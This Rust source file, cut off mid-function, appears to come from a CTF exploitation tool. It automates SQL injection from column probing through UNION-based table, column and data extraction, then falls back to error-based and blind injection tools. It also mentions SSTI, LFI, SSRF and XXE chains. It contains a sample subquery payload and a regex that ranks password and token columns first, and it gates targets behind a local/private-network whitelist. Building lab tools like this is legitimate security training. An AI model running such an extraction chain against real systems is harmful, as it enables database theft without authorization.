//! SQLi + Web 全链一把梭状态机（beta1 SQLi 闭环 + beta2 SSTI/cmd/LFI/SSRF/XXE/upload/noalnum/Web 注入链全自动）。
//!
//! 链路：投递 URL/参数 → orderby_probe 探列数 → union_probe 找回显列
//!      → union_extract tables → union_extract columns(逐表) → union_extract data → flag 正则
//! 一旦某步失败或没有回显，停下并给出 2–3 个可选方案（DecisionPoint），用户选定后继续。
//! 任意工具输出命中 flag 立即写回黑板 `flag`/`flags`，并停止后续步骤。

use crate::flags::extract_flags;
use crate::policy::TargetDecision;
use crate::runner::{RunRecord, Runner, RunnerError};
use crate::workspace::Workspace;
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value};
use std::collections::BTreeMap;
use std::path::PathBuf;
use std::time::{Duration, Instant};
use url::Url;

#[derive(Serialize, Deserialize, Clone, Debug, PartialEq, Eq)]
pub struct BranchAction {
    /// 选定分支后要执行的工具 id（None 表示仅提示/手动操作）
    pub tool: Option<String>,
    /// 传给工具的参数覆盖（会做 JSON → CLI 转换）
    pub overrides: BTreeMap<String, Value>,
    /// 给用户看的说明
    #[serde(default)]
    pub note: Option<String>,
}

#[derive(Serialize, Deserialize, Clone, Debug, PartialEq, Eq)]
pub struct BranchOption {
    pub id: String,
    pub label: String,
    pub detail: String,
    pub action: BranchAction,
}

#[derive(Serialize, Deserialize, Clone, Debug, PartialEq, Eq)]
pub struct DecisionPoint {
    pub id: String,
    pub step: String,
    pub title: String,
    pub reason: String,
    pub options: Vec<BranchOption>,
}

#[derive(Serialize, Deserialize, Clone, Debug)]
#[serde(tag = "status", rename_all = "snake_case")]
pub enum SqliOutcome {
    FlagFound {
        flag: String,
        message: String,
    },
    NeedsDecision {
        decision: DecisionPoint,
        message: String,
    },
    NeedsAuth {
        auth: TargetDecision,
        message: String,
    },
    Failed {
        message: String,
    },
    Done {
        message: String,
    },
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum NetErrorKind {
    ConnectionRefused,
    Timeout,
    Dns,
    Unreachable,
    Other,
}

impl NetErrorKind {
    pub fn label(self) -> &'static str {
        match self {
            NetErrorKind::ConnectionRefused => "connection_refused",
            NetErrorKind::Timeout => "timeout",
            NetErrorKind::Dns => "dns",
            NetErrorKind::Unreachable => "unreachable",
            NetErrorKind::Other => "network",
        }
    }
    pub fn title(self) -> &'static str {
        match self {
            NetErrorKind::ConnectionRefused => "连接被拒绝（端口未监听/服务未启动）",
            NetErrorKind::Timeout => "请求超时（目标不可达或响应过慢）",
            NetErrorKind::Dns => "DNS 解析失败（域名不存在或无法解析）",
            NetErrorKind::Unreachable => "网络不可达（路由/网段不可达）",
            NetErrorKind::Other => "网络连接失败",
        }
    }
    pub fn hint(self) -> &'static str {
        match self {
            NetErrorKind::ConnectionRefused => "请确认靶场/服务已启动、端口与主机地址正确；这不是漏洞未命中，也不代表 HTTP 4xx/5xx",
            NetErrorKind::Timeout => "请检查目标是否可达、防火墙/代理或适当调大超时/预算；这不是漏洞未命中响应",
            NetErrorKind::Dns => "请检查域名拼写、hosts 或 DNS 网络；这不是漏洞未命中响应",
            NetErrorKind::Unreachable => "请检查网络路由/网段/靶场地址是否可访问；这不是漏洞未命中响应",
            NetErrorKind::Other => "请检查目标服务与网络连通性（拒绝连接/超时/DNS/不可达）；这不是漏洞未命中响应",
        }
    }
}

fn classify_network_text(text: &str) -> Option<NetErrorKind> {
    let h = text.to_ascii_lowercase();
    if h.contains("[net:connection_refused]") || h.contains("connection refused") || h.contains("actively refused") || h.contains("econnrefused") || h.contains("10061") {
        return Some(NetErrorKind::ConnectionRefused);
    }
    if h.contains("[net:timeout]") || h.contains("timed out") || h.contains("read timeout") || h.contains("connect timeout") || h.contains("timeouterror") || h.contains("请求超时") {
        return Some(NetErrorKind::Timeout);
    }
    if h.contains("[net:dns]") || h.contains("name or service not known") || h.contains("getaddrinfo failed") || h.contains("nodename nor servname") || h.contains("temporary failure in name resolution") || h.contains("no such host") || h.contains("errno -2") || h.contains("errno -3") {
        return Some(NetErrorKind::Dns);
    }
    if h.contains("[net:unreachable]") || h.contains("network is unreachable") || h.contains("no route to host") || h.contains("host is down") {
        return Some(NetErrorKind::Unreachable);
    }
    if h.contains("[net:network]") || h.contains("failed to establish a new connection") || h.contains("max retries exceeded") || h.contains("connectionerror") {
        return Some(NetErrorKind::Other);
    }
    None
}

/// 判断一次工具执行是否属于传输层网络错误（连接拒绝 / 超时 / DNS / 不可达）；
/// HTTP 4xx/5xx 有正常响应，不会产出 `[net:*]` 标记，因此不会被归为此类。
pub(crate) fn network_error_of(rec: &RunRecord) -> Option<NetErrorKind> {
    if let Some(j) = &rec.json {
        for key in ["net_error", "network_error", "error_kind"] {
            if let Some(v) = j.get(key).and_then(|x| x.as_str()) {
                let marker = format!("[net:{}]", v.to_ascii_lowercase());
                if let Some(k) = classify_network_text(&marker) {
                    return Some(k);
                }
            }
        }
    }
    let hay = format!(
        "{}\n{}\n{}",
        rec.stdout,
        rec.stderr,
        rec.error.clone().unwrap_or_default()
    );
    classify_network_text(&hay)
}

pub struct Session {
    pub ws: Workspace,
    pub runner: Runner,
    /// 当前待选分支（option id → option），与 ws.decision 同步
    pub pending: BTreeMap<String, BranchOption>,
    pub exp_path: Option<PathBuf>,
    /// beta2+：当前一把梭的链（sqli / sqli_bool / sqli_time / sqli_err / xss / ssti / cmd / lfi / ssrf / xxe / upload / noalnum / nosql / crlf / hdr）
    pub active_chain: Option<String>,
    /// beta2：已尝试过的分支方案 id（避免反复给同一个方案，2–3 个试完就停）
    pub tried_options: Vec<String>,
    /// beta2：用户给 Web 链的额外参数（cmd/file/target/payload/sql/seconds...）
    pub web_options: Map<String, Value>,
    /// beta2 Plan：用户自备 LLM API Key（仅进程内存，不写配置文件）
    pub llm_api_key: Option<String>,
    /// beta2 Plan：尚无 Plan 时暂存的 LLM 配置
    pub llm_pending: Option<crate::plan::LlmConfig>,
    /// QA M1：一把梭全局墙钟预算（秒，默认 180）与截止时间
    pub wall_budget_s: u64,
    run_deadline: Option<Instant>,
    /// QA M1/M3：Plan 探测/执行遇到网络错误时，待网络重试的 (hypothesis_id, node_id)
    pub(crate) plan_network_pending: Option<(String, String)>,
    /// Plan：若附件整体就是单个 flag 形态的密文（如 picoCTF{...} 包裹的凯撒密文），
    /// 在解码链产出新 flag 前忽略它，避免把原文回显误判成答案。
    pub(crate) plan_source_flag: Option<String>,
}

impl Session {
    pub fn new(ws: Workspace, runner: Runner) -> Self {
        Self {
            ws,
            runner,
            pending: BTreeMap::new(),
            exp_path: None,
            active_chain: None,
            tried_options: Vec::new(),
            web_options: Map::new(),
            llm_api_key: None,
            llm_pending: None,
            wall_budget_s: 180,
            run_deadline: None,
            plan_network_pending: None,
            plan_source_flag: None,
        }
    }

    /// 设置一把梭全局墙钟预算（秒）；下一次 oneclick_* 调用生效。
    pub fn set_wall_budget_seconds(&mut self, seconds: u64) {
        self.wall_budget_s = seconds.max(1);
    }

    fn start_wall_budget(&mut self) {
        let dl = Instant::now() + Duration::from_secs(self.wall_budget_s.max(1));
        self.run_deadline = Some(dl);
        self.runner.deadline = Some(dl);
    }

    fn clear_wall_budget(&mut self) {
        self.run_deadline = None;
        self.runner.deadline = None;
    }

    /// 用户确认授权：把 host 加入当前工作区白名单（scan=true 时同时授权扫描/注入类操作）。
    pub fn authorize_target(&mut self, url: &str, scan: bool) -> Option<crate::policy::WhitelistEntry> {
        let e = self.ws.policy.authorize(url, scan);
        let _ = self.ws.save_state();
        e
    }

    pub fn check_target(&self, url: &str, scan: bool) -> TargetDecision {
        self.ws.policy.check(url, scan)
    }

    // ------------------------------------------------------------------
    // SQLi 一把梭
    // ------------------------------------------------------------------

    pub fn oneclick_sqli(
        &mut self,
        url: &str,
        param: Option<&str>,
        quote: Option<&str>,
        comment: Option<&str>,
    ) -> SqliOutcome {
        let url = url.trim();
        if url.is_empty() {
            return SqliOutcome::Failed {
                message: "请先填写目标 URL（例如 http://127.0.0.1:8899/vuln/get?id=1）".into(),
            };
        }
        let parsed = match Url::parse(url) {
            Ok(u) => u,
            Err(e) => {
                return SqliOutcome::Failed {
                    message: format!("URL 解析失败：{e}"),
                }
            }
        };
        let qs: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect();
        let param_val = param
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .or_else(|| qs.first().map(|(k, _)| k.clone()));
        let Some(param_val) = param_val else {
            return SqliOutcome::Failed {
                message: "URL 里没有查询参数，请用参数输入框指定注入参数名（如 id）".into(),
            };
        };
        let base = qs
            .iter()
            .find(|(k, _)| k == &param_val)
            .map(|(_, v)| v.clone())
            .filter(|v| !v.is_empty())
            .unwrap_or_else(|| "1".into());
        let quote_val = quote.unwrap_or("'").to_string();
        let comment_val = comment
            .filter(|s| !s.is_empty())
            .unwrap_or("-- -")
            .to_string();

        self.ws.plan = None;
        self.active_chain = Some("sqli".into());
        self.tried_options.clear();
        self.web_options = Map::new();
        self.start_wall_budget();
        // 播种基础事实
        self.ws.facts.set("target.url", url, "user");
        self.ws.facts.set("target.param", &param_val, "user");
        self.ws.facts.set("target.base", &base, "user");
        self.ws.facts.set("target.quote", &quote_val, "user");
        self.ws.facts.set("target.comment", &comment_val, "user");
        self.ws.decision = None;
        self.pending.clear();
        let _ = self.ws.save_state();

        // 授权白名单检查（扫描/注入类默认限本机/私网；首次需确认）
        let decision = self.ws.policy.check(url, true);
        if !decision.is_allowed() {
            return SqliOutcome::NeedsAuth {
                auth: decision,
                message: "目标尚未授权：确认后会把该 host 加入当前工作区白名单（仅本工作区有效）".into(),
            };
        }

        // 第 1 步：orderby_probe（quote/comment 由 target.* 事实绑定）
        match self.run_step("orderby_probe", Map::new()) {
            Ok(rec) => {
                if rec.status != "ok" || self.ws.facts.get("sqli.columns").is_none() {
                    return self.decision_orderby_failed(&rec);
                }
            }
            Err(out) => return out,
        }

        // 第 2 步：union_probe --cols
        self.stage_union_probe()
    }

    pub(crate) fn stage_union_probe(&mut self) -> SqliOutcome {
        let cols = self.ws.facts.get("sqli.columns").unwrap_or("").to_string();
        if cols.is_empty() {
            return self.decision_orderby_failed_msg("缺少 sqli.columns 事实，无法继续 UNION 探测");
        }
        let mut ov = Map::new();
        ov.insert("cols".into(), Value::String(cols));
        match self.run_step("union_probe", ov) {
            Ok(rec) => {
                if rec.status != "ok" || self.ws.facts.get("sqli.echo_col").is_none() {
                    return self.decision_union_failed(&rec);
                }
            }
            Err(out) => return out,
        }
        self.stage_extract()
    }

    pub(crate) fn stage_extract(&mut self) -> SqliOutcome {
        let cols = self.ws.facts.get("sqli.columns").unwrap_or("3").to_string();
        let pos = self.ws.facts.get("sqli.echo_col").unwrap_or("1").to_string();

        // 3) 枚举表
        let mut ov = Map::new();
        ov.insert("cols".into(), Value::String(cols.clone()));
        ov.insert("pos".into(), Value::String(pos.clone()));
        ov.insert("what".into(), Value::String("tables".into()));
        match self.run_step("union_extract", ov) {
            Ok(rec) => {
                if rec.status != "ok" || self.ws.facts.get("sqli.tables").is_none() {
                    return self.decision_tables_failed(&rec);
                }
            }
            Err(out) => return out,
        }

        // 4) 逐表枚举列，再抽候选字段
        let tables_raw = self.ws.facts.get("sqli.tables").unwrap_or("").to_string();
        let tables: Vec<String> = tables_raw
            .split(',')
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty() && !s.starts_with("sqlite_"))
            .take(8)
            .collect();
        if tables.is_empty() {
            return self.decision_tables_failed_msg("sqli.tables 为空：没有可枚举的表");
        }

        let col_pref = Regex::new(r"(?i)(flag|secret|value|password|passwd|key|token|content)").unwrap();
        for table in &tables {
            let mut ov = Map::new();
            ov.insert("cols".into(), Value::String(cols.clone()));
            ov.insert("pos".into(), Value::String(pos.clone()));
            ov.insert("what".into(), Value::String("columns".into()));
            ov.insert("table".into(), Value::String(table.clone()));
            let col_rec = match self.run_step("union_extract", ov) {
                Ok(r) => r,
                Err(out) => return out,
            };
            let cols_text = col_rec
                .json
                .as_ref()
                .and_then(|j| j.get("value"))
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            if cols_text.trim().is_empty() {
                continue;
            }
            self.ws
                .facts
                .set(&format!("sqli.columns.{table}"), &cols_text, "union_extract");
            let mut columns: Vec<String> = cols_text
                .split(',')
                .map(|s| s.trim().to_string())
                .filter(|s| !s.is_empty())
                .collect();
            // 候选列排序：flag 优先，其次名字像敏感字段的，最后兜底第一列
            columns.sort_by_key(|c| {
                let lc = c.to_ascii_lowercase();
                if lc == "flag" {
                    0
                } else if lc.contains("flag") {
                    1
                } else if col_pref.is_match(c) {
                    2
                } else {
                    3
                }
            });
            for column in columns.iter().take(2) {
                let mut ov = Map::new();
                ov.insert("cols".into(), Value::String(cols.clone()));
                ov.insert("pos".into(), Value::String(pos.clone()));
                ov.insert("what".into(), Value::String("data".into()));
                ov.insert("table".into(), Value::String(table.clone()));
                ov.insert("column".into(), Value::String(column.clone()));
                let data_rec = match self.run_step("union_extract", ov) {
                    Ok(r) => r,
                    Err(out) => return out,
                };
                if let Some(flag) = data_rec.flag.clone() {
                    self.ws
                        .facts
                        .set("sqli.flag_table", table.clone(), "solver");
                    self.ws
                        .facts
                        .set("sqli.flag_column", column.clone(), "solver");
                    self.ws.decision = None;
                    self.pending.clear();
                    let _ = self.ws.save_state();
                    return SqliOutcome::FlagFound {
                        flag: flag.clone(),
                        message: format!("已从 {table}.{column} 取到 flag，可通过右侧导出 exp.py / writeup.md / 做题包 zip"),
                    };
                }
            }
        }
        self.decision_no_flag()
    }

    // ------------------------------------------------------------------
    // 分支决策
    // ------------------------------------------------------------------

    fn build_decision(
        &mut self,
        id: &str,
        step: &str,
        title: &str,
        reason: &str,
        options: Vec<BranchOption>,
    ) -> SqliOutcome {
        if options.len() < 2 {
            return SqliOutcome::Failed {
                message: format!("{title}：{reason}"),
            };
        }
        let dp = DecisionPoint {
            id: id.to_string(),
            step: step.to_string(),
            title: title.to_string(),
            reason: reason.to_string(),
            options,
        };
        self.pending.clear();
        for o in &dp.options {
            self.pending.insert(o.id.clone(), o.clone());
        }
        self.ws.decision = Some(dp.clone());
        let _ = self.ws.save_state();
        SqliOutcome::NeedsDecision {
            decision: dp,
            message: "自动链路已暂停：请在 2–3 个方案中选择一个继续".into(),
        }
    }

    fn decision_orderby_failed(&mut self, rec: &RunRecord) -> SqliOutcome {
        let reason = format!(
            "orderby_probe 未得到列数（状态 {}，退出码 {:?}）：{}",
            rec.status,
            rec.exit_code,
            rec.stderr.lines().next().unwrap_or("").chars().take(160).collect::<String>()
        );
        self.decision_orderby_failed_msg(&reason)
    }

    fn decision_orderby_failed_msg(&mut self, reason: &str) -> SqliOutcome {
        let options = vec![
            BranchOption {
                id: "retry-orderby-numeric".into(),
                label: "数字型重试（quote 置空）".into(),
                detail: "可能是数字型注入点，清空闭合引号再跑一次 orderby_probe".into(),
                action: BranchAction {
                    tool: Some("orderby_probe".into()),
                    overrides: BTreeMap::from([("quote".to_string(), Value::String("".into()))]),
                    note: Some("数字型：--quote \"\"".into()),
                },
            },
            BranchOption {
                id: "union-scan".into(),
                label: "UNION 自动扫列".into(),
                detail: "跳过 orderby，用 union_probe --union-scan 从 1 列试到 20 列".into(),
                action: BranchAction {
                    tool: Some("union_probe".into()),
                    overrides: BTreeMap::from([
                        ("union-scan".to_string(), Value::String("true".into())),
                        ("max".to_string(), Value::String("20".into())),
                    ]),
                    note: None,
                },
            },
            BranchOption {
                id: "bool-compare".into(),
                label: "改用布尔盲注判据".into(),
                detail: "无回显时用 bool_compare 找 OK/FAIL 两种响应作为真假判据".into(),
                action: BranchAction {
                    tool: Some("bool_compare".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
        ];
        self.build_decision("orderby_failed", "orderby_probe", "列数探测失败", reason, options)
    }

    fn decision_union_failed(&mut self, rec: &RunRecord) -> SqliOutcome {
        let visible_empty = rec
            .json
            .as_ref()
            .and_then(|j| j.get("visible"))
            .and_then(|v| v.as_array())
            .map(|a| a.is_empty())
            .unwrap_or(false);
        let reason = if visible_empty {
            "UNION 写入成功但没有回显列：可能页面不回显（盲注）或被过滤".to_string()
        } else {
            format!(
                "union_probe 失败（状态 {}，退出码 {:?}）：{}",
                rec.status,
                rec.exit_code,
                rec.stderr.lines().next().unwrap_or("").chars().take(160).collect::<String>()
            )
        };
        let options = vec![
            BranchOption {
                id: "err-payload".into(),
                label: "报错注入探测".into(),
                detail: "用 err_payload 试 extractvalue/updatexml 等报错回显".into(),
                action: BranchAction {
                    tool: Some("err_payload".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
            BranchOption {
                id: "bool-compare".into(),
                label: "布尔盲注判据".into(),
                detail: "用 bool_compare 判断 true/false 两种页面响应".into(),
                action: BranchAction {
                    tool: Some("bool_compare".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
            BranchOption {
                id: "time-calibrate".into(),
                label: "时间盲注校准".into(),
                detail: "用 time_calibrate 校准 sleep 延迟阈值（完全无回显时）".into(),
                action: BranchAction {
                    tool: Some("time_calibrate".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
        ];
        self.build_decision("union_probe_failed", "union_probe", "UNION 回显探测失败", &reason, options)
    }

    fn decision_tables_failed(&mut self, rec: &RunRecord) -> SqliOutcome {
        let reason = format!(
            "union_extract tables 失败（状态 {}，退出码 {:?}）：{}",
            rec.status,
            rec.exit_code,
            rec.stderr.lines().next().unwrap_or("").chars().take(160).collect::<String>()
        );
        self.decision_tables_failed_msg(&reason)
    }

    fn decision_tables_failed_msg(&mut self, reason: &str) -> SqliOutcome {
        let options = vec![
            BranchOption {
                id: "err-payload".into(),
                label: "报错注入探测".into(),
                detail: "用 err_payload 试 extractvalue/updatexml 等报错回显".into(),
                action: BranchAction {
                    tool: Some("err_payload".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
            BranchOption {
                id: "bool-compare".into(),
                label: "布尔盲注判据".into(),
                detail: "用 bool_compare 找页面真假状态，再决定是否跑 bool_engine".into(),
                action: BranchAction {
                    tool: Some("bool_compare".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
            BranchOption {
                id: "time-calibrate".into(),
                label: "时间盲注校准".into(),
                detail: "完全无回显时用 time_calibrate 校准延迟基线".into(),
                action: BranchAction {
                    tool: Some("time_calibrate".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
        ];
        self.build_decision("tables_failed", "union_extract", "库表枚举失败", reason, options)
    }

    fn decision_no_flag(&mut self) -> SqliOutcome {
        let options = vec![
            BranchOption {
                id: "err-extract-flag".into(),
                label: "报错注入取 flag".into(),
                detail: "err_extract --what flag：如果目标有回显的 SQL 报错可换一条路".into(),
                action: BranchAction {
                    tool: Some("err_extract".into()),
                    overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                    note: None,
                },
            },
            BranchOption {
                id: "bool-engine-flag".into(),
                label: "布尔盲注取 flag".into(),
                detail: "bool_engine 用子查询问 flag（需要先确认 OK/FAIL 判据）".into(),
                action: BranchAction {
                    tool: Some("bool_engine".into()),
                    overrides: BTreeMap::from([
                        (
                            "sql".to_string(),
                            Value::String("(SELECT flag FROM users LIMIT 1)".into()),
                        ),
                        ("true".to_string(), Value::String("OK".into())),
                        ("false".to_string(), Value::String("FAIL".into())),
                    ]),
                    note: Some("表/列名可按实际情况修改".into()),
                },
            },
            BranchOption {
                id: "flag-hunt".into(),
                label: "flag_hunt 全量扫".into(),
                detail: "用 v1 的 flag_hunt 脚本把常见表/列再扫一遍".into(),
                action: BranchAction {
                    tool: Some("flag_hunt".into()),
                    overrides: BTreeMap::from([("max-cols".to_string(), Value::String("20".into()))]),
                    note: None,
                },
            },
        ];
        self.build_decision(
            "no_flag",
            "union_extract",
            "一把梭未直接拿到 flag",
            "已枚举库表并尝试候选列，但输出里没有匹配到 flag 正则；可选其他注入路线继续",
            options,
        )
    }

    fn decision_branch_failed(&mut self, from_label: &str, rec: &RunRecord, tried: &[&str]) -> SqliOutcome {
        let reason = format!(
            "{} 未产出 flag（状态 {}，退出码 {:?}）",
            from_label, rec.status, rec.exit_code
        );
        let candidates: Vec<(&str, &str, &str, BranchAction)> = vec![
            (
                "err-extract-flag",
                "报错注入取 flag",
                "err_extract --what flag",
                BranchAction {
                    tool: Some("err_extract".into()),
                    overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                    note: None,
                },
            ),
            (
                "bool-compare",
                "布尔盲注判据",
                "bool_compare 找真假响应",
                BranchAction {
                    tool: Some("bool_compare".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            ),
            (
                "time-calibrate",
                "时间盲注校准",
                "time_calibrate 校准延迟",
                BranchAction {
                    tool: Some("time_calibrate".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            ),
        ];
        let options: Vec<BranchOption> = candidates
            .into_iter()
            .filter(|(id, _, _, _)| !tried.contains(id))
            .map(|(id, label, detail, action)| BranchOption {
                id: id.to_string(),
                label: label.to_string(),
                detail: detail.to_string(),
                action,
            })
            .collect();
        if options.is_empty() {
            return SqliOutcome::Done {
                message: format!("{reason}；所有预设分支均已尝试，可手动在右侧运行脚本或调整参数"),
            };
        }
        self.build_decision("branch_failed", "branch", "分支执行未命中", &reason, options)
    }

    // ------------------------------------------------------------------
    // QA M1：全局墙钟预算 + 网络错误分支
    // ------------------------------------------------------------------

    fn wall_budget_decision(&mut self) -> SqliOutcome {
        let secs = self.wall_budget_s.max(1);
        let options = vec![
            BranchOption {
                id: "budget-continue".into(),
                label: "追加一轮墙钟预算并继续".into(),
                detail: format!("重新获得 {secs}s 全局预算，从当前链入口继续（既有事实/动作保留）"),
                action: BranchAction { tool: None, overrides: BTreeMap::new(), note: Some("wall-budget-continue".into()) },
            },
            BranchOption {
                id: "budget-stop".into(),
                label: "停止并保留现场".into(),
                detail: "停止自动执行；保留当前动作与事实，可稍后手动重跑或重新输入目标".into(),
                action: BranchAction { tool: None, overrides: BTreeMap::new(), note: Some("wall-budget-stop".into()) },
            },
        ];
        let reason = format!(
            "一把梭全局墙钟预算耗尽（超过 {secs}s）：已停止继续发起请求；可追加预算继续或停止并保留现场"
        );
        let dp = DecisionPoint {
            id: "wall_budget_exhausted".into(),
            step: "budget".into(),
            title: "全局墙钟预算耗尽".into(),
            reason: reason.clone(),
            options,
        };
        self.ws.decision = Some(dp.clone());
        self.pending.clear();
        for o in &dp.options { self.pending.insert(o.id.clone(), o.clone()); }
        let _ = self.ws.save_state();
        SqliOutcome::NeedsDecision { decision: dp, message: reason }
    }

    pub(crate) fn network_decision(&mut self, kind: NetErrorKind, detail: &str) -> SqliOutcome {
        let target = self.ws.facts.get("target.url").unwrap_or("").to_string();
        let options = vec![
            BranchOption {
                id: "network-retry".into(),
                label: "重试连接".into(),
                detail: "确认靶场/服务已启动或网络恢复后，重新尝试当前目标（网络错误不消耗假设判定）".into(),
                action: BranchAction { tool: None, overrides: BTreeMap::new(), note: Some("network-retry".into()) },
            },
            BranchOption {
                id: "network-manual".into(),
                label: "保留现场，手动排查".into(),
                detail: "停止自动执行；检查目标 URL/端口、DNS、防火墙/代理或靶场服务后重新发起".into(),
                action: BranchAction { tool: None, overrides: BTreeMap::new(), note: Some("network-manual".into()) },
            },
        ];
        let title = format!("网络错误：{}", kind.title());
        let reason = format!(
            "{}（{}）{}。{}；HTTP 4xx/5xx 属于正常响应，不会进入网络错误分支",
            kind.hint(),
            kind.label(),
            if target.is_empty() { String::new() } else { format!("；目标：{target}") },
            if detail.is_empty() { String::new() } else { format!("；详情：{detail}") }
        );
        let dp = DecisionPoint {
            id: "network_error".into(),
            step: "network".into(),
            title,
            reason: reason.clone(),
            options,
        };
        self.ws.decision = Some(dp.clone());
        self.pending.clear();
        for o in &dp.options { self.pending.insert(o.id.clone(), o.clone()); }
        if let Some(plan) = self.ws.plan.as_mut() {
            plan.status = crate::plan::PlanStatus::NeedsDecision;
            plan.decision = Some(dp.clone());
            plan.message = reason.clone();
        }
        let _ = self.ws.save_state();
        SqliOutcome::NeedsDecision { decision: dp, message: reason }
    }

    /// 记录网络类待重试假设（Plan 探测/执行失败时调用），保持候选不被误判为 Rejected。
    fn network_pause_if_needed(&mut self, kind: NetErrorKind, rec: &RunRecord) -> Option<SqliOutcome> {
        if self.ws.plan.is_none() {
            return Some(self.network_decision(kind, ""));
        }
        if self.ws.plan.as_ref().map(|p| p.decision.as_ref().map(|d| d.id == "network_error").unwrap_or(false)).unwrap_or(false) {
            return None;
        }
        let pending = {
            let plan = self.ws.plan.as_ref()?;
            let running = plan
                .hypotheses
                .iter()
                .find(|h| h.status == crate::plan::HypothesisStatus::Running)
                .map(|h| h.id.clone());
            let active = plan.active_hypothesis.clone();
            let hid = running.clone().or(active);
            let node = hid.as_ref().and_then(|id| {
                plan.nodes
                    .iter()
                    .rev()
                    .find(|n| n.hypothesis_id.as_deref() == Some(id.as_str()) && n.status == crate::plan::NodeStatus::Running)
                    .map(|n| n.id.clone())
            });
            (hid, node, running.is_some())
        };
        if let Some(plan) = self.ws.plan.as_mut() {
            for h in plan.hypotheses.iter_mut() {
                if h.status == crate::plan::HypothesisStatus::Running {
                    h.status = crate::plan::HypothesisStatus::Candidate;
                    h.probe_done = false;
                    h.prune_reason = None;
                }
            }
            for n in plan.nodes.iter_mut() {
                if n.status == crate::plan::NodeStatus::Running && n.kind == "probe" {
                    n.status = crate::plan::NodeStatus::Pending;
                }
            }
            if let Some(nid) = &pending.1 {
                if let Some(n) = plan.nodes.iter_mut().find(|n| &n.id == nid) {
                    n.status = crate::plan::NodeStatus::Failed;
                    n.evidence.push(format!("网络错误（{}）", kind.label()));
                }
            }
            plan.status = crate::plan::PlanStatus::NeedsDecision;
        }
        self.plan_network_pending = pending.0.clone().map(|h| (h, pending.1.clone().unwrap_or_default()));
        let detail = format!("{} 状态={} 退出码={:?}", rec.tool, rec.status, rec.exit_code);
        Some(self.network_decision(kind, &detail))
    }

    /// 重试当前一把梭链（网络重试 / 墙钟预算追加后继续）。
    fn retry_active_chain(&mut self) -> SqliOutcome {
        let chain = self
            .active_chain
            .clone()
            .or_else(|| self.ws.facts.get("web.chain").map(|s| s.to_string()))
            .unwrap_or_else(|| "sqli".into());
        let url = self.ws.facts.get("target.url").unwrap_or("").to_string();
        if url.is_empty() {
            return SqliOutcome::Failed { message: "缺少 target.url，无法重试；请重新输入目标 URL".into() };
        }
        let param = self.ws.facts.get("target.param").map(|s| s.to_string());
        let quote = self.ws.facts.get("target.quote").map(|s| s.to_string());
        let comment = self.ws.facts.get("target.comment").map(|s| s.to_string());
        let opts = self.web_options.clone();
        self.ws.decision = None;
        self.pending.clear();
        let out = if chain == "sqli" {
            self.oneclick_sqli(&url, param.as_deref(), quote.as_deref(), comment.as_deref())
        } else {
            self.oneclick_web(
                &chain,
                &url,
                param.as_deref(),
                quote.as_deref(),
                comment.as_deref(),
                if opts.is_empty() { None } else { Some(&opts) },
            )
        };
        if let SqliOutcome::FlagFound { .. } = &out {
            self.clear_wall_budget();
        }
        out
    }

    /// 用户在分支卡片上选定一个方案：执行其工具，并按结果继续下一步。
    pub fn choose_branch(&mut self, option_id: &str) -> SqliOutcome {
        let Some(dp) = self.ws.decision.clone() else {
            return SqliOutcome::Failed {
                message: "当前没有待选择的决策点".into(),
            };
        };
        let Some(opt) = dp.options.iter().find(|o| o.id == option_id).cloned() else {
            let avail = dp.options.iter().map(|o| o.id.clone()).collect::<Vec<_>>().join(", ");
            return SqliOutcome::Failed {
                message: format!("未知方案：{option_id}（可能属于上一轮决策，当前可选：{avail}）"),
            };
        };
        let chain = self.active_chain.clone().unwrap_or_else(|| "sqli".to_string());
        if !self.tried_options.contains(&option_id.to_string()) {
            self.tried_options.push(option_id.to_string());
        }
        self.ws.decision = None;
        self.pending.clear();
        // QA M1：网络类 / 全局墙钟预算分支（Plan 决策在 plan_choose 中已单独拦截）
        if option_id == "network-retry" {
            return self.retry_active_chain();
        }
        if option_id == "network-manual" {
            let _ = self.ws.save_state();
            return SqliOutcome::Done {
                message: "已停止自动执行并保留现场；请检查靶场/端口/DNS/网络连通性后重试".into(),
            };
        }
        if option_id == "budget-continue" && self.ws.plan.is_none() {
            return self.retry_active_chain();
        }
        if option_id == "budget-stop" && self.ws.plan.is_none() {
            let _ = self.ws.save_state();
            return SqliOutcome::Done {
                message: "墙钟预算耗尽后用户选择停止；现场已保留，可稍后重新运行或调整预算".into(),
            };
        }
        let Some(tool) = opt.action.tool.clone() else {
            let _ = self.ws.save_state();
            return SqliOutcome::Done {
                message: opt
                    .action
                    .note
                    .clone()
                    .unwrap_or_else(|| "已记录选择（无自动动作）".into()),
            };
        };
        let mut ov = Map::new();
        for (k, v) in &opt.action.overrides {
            ov.insert(k.clone(), v.clone());
        }
        // 用户在分支里选了 quote 覆盖（如数字型 quote=""）：同步写回黑板，后续步骤才能继续用
        if let Some(qv) = ov.get("quote").cloned() {
            let qs = match qv {
                Value::String(x) => x,
                other => other.to_string(),
            };
            self.ws.facts.set("target.quote", qs, "branch");
        }
        let rec = match self.run_step(&tool, ov) {
            Ok(r) => r,
            Err(out) => return out,
        };
        if let Some(flag) = rec.flag.clone() {
            let _ = self.ws.save_state();
            return SqliOutcome::FlagFound {
                flag: flag.clone(),
                message: format!("方案「{}」命中 flag", opt.label),
            };
        }
        if chain != "sqli" {
            return self.continue_chain_branch(&chain, &tool, &rec, option_id, &opt.label);
        }
        // 某些分支执行完可能会补全事实 → 继续后续阶段
        match tool.as_str() {
            "orderby_probe" => {
                if rec.status == "ok" && self.ws.facts.get("sqli.columns").is_some() {
                    let _ = self.ws.save_state();
